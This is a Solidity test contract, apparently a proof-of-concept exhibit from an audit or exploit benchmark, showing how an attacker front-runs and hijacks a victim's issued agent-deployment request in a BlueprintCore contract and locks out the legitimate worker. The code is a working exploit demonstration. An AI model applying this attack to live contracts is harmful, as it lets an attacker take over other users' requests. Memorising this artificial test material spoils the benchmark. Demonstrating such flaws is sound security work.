// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_446_L09_r1 is ExhibitHarness {
    address constant VICTIM = address(0x71C7);
    address constant ATTACKER = address(0xA77AC4);
    address constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
    }

    function _createIssuedRequest(address user, bytes32 pid) private returns (bytes32 reqId) {
        vm.prank(user);
        reqId = blueprint.createAgentWithToken(
            pid, "proposal", address(0), "https://server", address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _attacker(ATTACKER);

        _setupPayment();

        // Request A: legitimate worker pickup succeeds before the attack.
        bytes32 pidA = keccak256("projA");
        bytes32 reqA = _createIssuedRequest(VICTIM, pidA);

        vm.prank(WORKER);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pidA, reqA))
        );
        assertTrue(okBefore, "legitimate worker pickup failed before attack");

        // Request B: attacker front-runs and hijacks the issued request.
        bytes32 pidB = keccak256("projB");
        bytes32 reqB = _createIssuedRequest(VICTIM, pidB);

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pidB, reqB);
        (, address dw) = blueprint.requestDeploymentStatus(reqB);
        assertEq(dw, ATTACKER, "attacker did not become deploy worker");

        // Fresh legitimate worker pickup on B must now revert.
        vm.prank(WORKER);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pidB, reqB))
        );
        assertFalse(okAfter, "worker could still pick up hijacked request");
    }
}
